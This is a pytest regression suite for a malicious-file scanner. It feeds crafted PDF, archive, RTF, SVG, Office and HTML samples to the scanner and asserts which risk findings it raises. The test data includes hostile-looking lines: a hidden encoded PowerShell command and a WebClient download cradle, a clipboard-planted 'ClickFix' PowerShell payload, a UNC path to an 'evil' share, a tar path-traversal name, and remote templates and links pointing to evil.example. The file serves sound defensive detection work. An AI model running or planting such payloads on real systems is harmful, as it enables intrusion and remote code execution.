# Регресійні тести за результатами аудиту: кожен випадок раніше пропускався ботом.
# Зразки інертні: це лише структура, без робочого шкідливого коду.
import base64
import bz2
import gzip
import io
import lzma
import tarfile
import zipfile
import zlib

import pytest

from filetrust.pipeline import analyze
from filetrust.scoring.explain import assess

MZ = b"MZ" + b"\x90\x00" * 100


def run(tmp_path, name, data):
    p = tmp_path / "s.bin"
    p.write_bytes(data)
    info, findings = analyze(p, name)
    return info, {f.id for f in findings}, assess(findings).total


def zipb(files):
    b = io.BytesIO()
    with zipfile.ZipFile(b, "w") as z:
        for n, d in files.items():
            z.writestr(n, d)
    return b.getvalue()


def tarb(files, mode="w:gz"):
    b = io.BytesIO()
    with tarfile.open(fileobj=b, mode=mode) as t:
        for n, d in files.items():
            ti = tarfile.TarInfo(n)
            ti.size = len(d)
            t.addfile(ti, io.BytesIO(d))
    return b.getvalue()


def pdf(body):
    return b"%PDF-1.7\n" + body + b"\n%%EOF\n"


JS = b"3 0 obj\n<< /S /JavaScript /JS (app.launchURL\\(1\\)) /OpenAction >>\nendobj"


def objstm(inner, filt, enc):
    return (b"1 0 obj\n<< /Type /ObjStm /N 1 /First 5 /Filter " + filt + b" >>\nstream\n"
            + enc(inner) + b"\nendstream\nendobj\n")


a85 = lambda d: base64.a85encode(d, adobe=True)


# ---------- PDF ----------
def test_pdf_printf_exploit_not_treated_as_form_js(tmp_path):
    body = (b"1 0 obj\n<< /OpenAction << /S /JavaScript /JS "
            b"(AFNumber_Format\\(1\\); util.printf\\(\"%45000f\",n\\);) >> >>\nendobj")
    _, ids, total = run(tmp_path, "a.pdf", pdf(body))
    assert "PDF_JAVASCRIPT" in ids and total >= 30


@pytest.mark.parametrize("filt,enc", [
    (b"/FlateDecode", zlib.compress),
    (b"[/ASCII85Decode /FlateDecode]", lambda d: a85(zlib.compress(d))),
    (b"[/ASCIIHexDecode /FlateDecode]", lambda d: zlib.compress(d).hex().encode() + b">"),
])
def test_pdf_javascript_inside_object_stream_is_found(tmp_path, filt, enc):
    _, ids, _ = run(tmp_path, "a.pdf", pdf(objstm(JS, filt, enc)))
    assert "PDF_JAVASCRIPT" in ids


def test_pdf_unreadable_object_stream_is_flagged(tmp_path):
    data = pdf(objstm(JS, b"/FlateDecode", lambda d: b"not-zlib-at-all"))
    _, ids, total = run(tmp_path, "a.pdf", data)
    assert "PDF_HIDDEN_OBJECTS" in ids and total >= 30


def test_pdf_encrypted_is_low_info_only(tmp_path):
    data = pdf(b"/Encrypt 9 0 R\n" + objstm(JS, b"/FlateDecode", lambda d: bytes(x ^ 0x5A for x in zlib.compress(d))))
    _, ids, total = run(tmp_path, "a.pdf", data)
    assert "PDF_ENCRYPTED" in ids and "PDF_HIDDEN_OBJECTS" not in ids and total < 30


def test_pdf_submit_goto_unc_xfa(tmp_path):
    assert "PDF_SUBMIT_FORM" in run(tmp_path, "a.pdf", pdf(
        b"<< /S /SubmitForm /F << /FS /URL /F (https://example.com/p) >> >>"))[1]
    assert "PDF_REMOTE_GOTO" in run(tmp_path, "a.pdf", pdf(b"<< /S /GoToR /F (a.pdf) >>"))[1]
    assert "PDF_UNC_PATH" in run(tmp_path, "a.pdf", pdf(b"<< /S /GoToR /F (\\\\\\\\evil\\\\share\\\\a.pdf) >>"))[1]
    xfa = pdf(b"/XFA 4 0 R\n4 0 obj\n<< >>\nstream\n<xdp><script>app.launchURL(1)</script></xdp>\nendstream\nendobj")
    assert "PDF_XFA_SCRIPT" in run(tmp_path, "a.pdf", xfa)[1]


def test_clean_pdf_and_form_js_stay_quiet(tmp_path):
    assert run(tmp_path, "a.pdf", pdf(b"<< /Type /Catalog >>"))[2] == 0
    form = pdf(b"1 0 obj<</S/JavaScript/JS(AFNumber_Format\\(2,0,0,0,\"\",true\\);)>>endobj")
    assert run(tmp_path, "a.pdf", form)[2] < 30


# ---------- архіви ----------
@pytest.mark.parametrize("mode,name", [("w:gz", "a.tar.gz"), ("w:bz2", "a.tar.bz2"), ("w:xz", "a.tar.xz")])
def test_tar_with_exe_is_flagged(tmp_path, mode, name):
    _, ids, total = run(tmp_path, name, tarb({"setup.exe": MZ}, mode))
    assert "ARCHIVE_EXEC" in ids and total >= 60


def test_tar_path_traversal_and_clean(tmp_path):
    assert "ARCHIVE_PATH_TRAVERSAL" in run(tmp_path, "a.tar.gz", tarb({"../../etc/x": b"x"}))[1]
    assert run(tmp_path, "a.tar.gz", tarb({"readme.txt": b"hi"}))[2] == 0
    assert run(tmp_path, "a.gz", gzip.compress(b"hello"))[2] == 0
    assert "ARCHIVE_EXEC" in run(tmp_path, "a.gz", gzip.compress(MZ))[1]


def test_tar_bomb_is_capped(tmp_path, monkeypatch):
    from filetrust.analyzers import archive
    monkeypatch.setattr(archive, "MAX_TAR_BYTES", 1024 * 1024)
    _, ids, _ = run(tmp_path, "a.tar.gz", tarb({"big.bin": b"\0" * (4 * 1024 * 1024)}))
    assert "ARCHIVE_BOMB" in ids


def test_nested_zip_with_exe(tmp_path):
    _, ids, total = run(tmp_path, "a.zip", zipb({"inner.zip": zipb({"run.exe": MZ})}))
    assert "ARCHIVE_EXEC" in ids and total >= 60


@pytest.mark.parametrize("member", ["a.dll", "a.wsf", "a.vbe", "a.iso", "a.url"])
def test_new_risky_extensions_in_archive(tmp_path, member):
    assert run(tmp_path, "a.zip", zipb({member: b"x" * 50}))[2] >= 30


@pytest.mark.parametrize("name", ["a.pdf.vbe", "a.pdf.iso", "a.pdf.url", "a.docx.dll"])
def test_double_extension_with_new_extensions(tmp_path, name):
    assert "DOUBLE_EXT" in run(tmp_path, name, b"x" * 50)[1]


def test_iso_is_detected_and_risky(tmp_path):
    iso = b"\0" * 0x8001 + b"CD001" + b"\0" * 2048
    info, ids, total = run(tmp_path, "disk.iso", iso)
    assert info.kind == "iso" and "RISKY_FILE" in ids and total >= 30


# ---------- RTF, SVG, текст ----------
def test_rtf(tmp_path):
    eq = b"{\\rtf1{\\object\\objemb{\\*\\objclass Equation.3}{\\objdata 0105}}}"
    assert "RTF_EQUATION" in run(tmp_path, "a.rtf", eq)[1]
    tpl = b"{\\rtf1{\\*\\template http://evil.example/t.dotm}}"
    assert "RTF_REMOTE_TEMPLATE" in run(tmp_path, "a.rtf", tpl)[1]
    assert run(tmp_path, "a.rtf", b"{\\rtf1\\ansi Hello}")[2] == 0


def test_svg(tmp_path):
    bad = b"<svg xmlns='http://www.w3.org/2000/svg'><script>alert(1)</script></svg>"
    ok = b"<svg xmlns='http://www.w3.org/2000/svg'><circle r='5'/></svg>"
    assert run(tmp_path, "a.svg", bad)[2] >= 30
    assert run(tmp_path, "a.svg", ok)[2] == 0


def test_script_text(tmp_path):
    ps = b"powershell -w hidden -enc AAAA\r\nInvoke-Expression (New-Object Net.WebClient).DownloadString('x')\r\n"
    assert run(tmp_path, "note.txt", ps)[2] >= 30
    assert run(tmp_path, "note.txt", b"hello, shopping list: milk, eggs\n")[2] == 0
    prose = b"How to detect mshta.exe and powershell -enc in logs. Never run unknown .exe files.\n"
    assert run(tmp_path, "notes.txt", prose)[2] == 0      # розповідь про атаку не є атакою
    enc = b"powershell -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMA\r\n"
    assert run(tmp_path, "run.txt", enc)[2] >= 30


# ---------- Office ----------
def office(parts):
    p = {"[Content_Types].xml": b"<Types/>"}
    p.update(parts)
    return zipb(p)


REL = (b'<Relationships><Relationship Id="1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/%s" '
       b'Target="%s" TargetMode="External"/></Relationships>')


def test_office_extra_vectors(tmp_path):
    assert "OFFICE_XLM_MACRO" in run(tmp_path, "a.xlsx", office({"xl/macrosheets/sheet1.xml": b"<x/>"}))[1]
    assert "OFFICE_ACTIVEX" in run(tmp_path, "a.docx", office({"word/activeX/activeX1.bin": b"x"}))[1]
    assert "OFFICE_PPT_PROGRAM" in run(tmp_path, "a.pptx", office({"ppt/slides/slide1.xml": b'<a:hlinkClick action="ppaction://program"/>'}))[1]
    ext = office({"xl/externalLinks/_rels/e.xml.rels": REL % (b"externalLinkPath", b"http://evil.example/x.xls")})
    assert "OFFICE_REMOTE_CONTENT" in run(tmp_path, "a.xlsx", ext)[1]
    emb = office({"word/embeddings/oleObject1.bin": b"junk This program cannot be run in DOS mode junk"})
    assert "OFFICE_EMBEDDED_EXEC" in run(tmp_path, "a.docx", emb)[1]


def test_office_clean_external_image_is_quiet(tmp_path):
    img = office({"word/_rels/document.xml.rels": REL % (b"image", b"http://example.com/p.png")})
    assert run(tmp_path, "a.docx", img)[2] < 30


# ---------- HTML ----------
@pytest.mark.parametrize("html,rule", [
    (b"<html><iframe src='data:text/html;base64,PHNjcmlwdD4='></iframe></html>", "HTML_DATA_URI"),
    (b"<html><a href='vbscript:x'>x</a></html>", "HTML_DANGEROUS_SCHEME"),
    (b"<html><script>location='ms-msdt:/id PCWDiagnostic'</script></html>", "HTML_PROTOCOL_HANDLER"),
    (b"<html><script>navigator.clipboard.writeText('powershell -w hidden -enc AAA')</script></html>", "HTML_CLICKFIX"),
])
def test_html_extra_vectors(tmp_path, html, rule):
    assert rule in run(tmp_path, "a.html", html)[1]


def test_html_payload_after_padding_is_still_found(tmp_path):
    pad = b"<p>x</p>" * 100_000          # більше за ліміт розбору парсера
    page = b"<html>" + pad + b"<a href='vbscript:x'>x</a></html>"
    assert "HTML_DANGEROUS_SCHEME" in run(tmp_path, "a.html", page)[1]


def test_clean_html_with_javascript_void_is_quiet(tmp_path):
    page = b"<html><a href='javascript:void(0)'>menu</a><script>var a=1;</script></html>"
    assert run(tmp_path, "a.html", page)[2] < 30
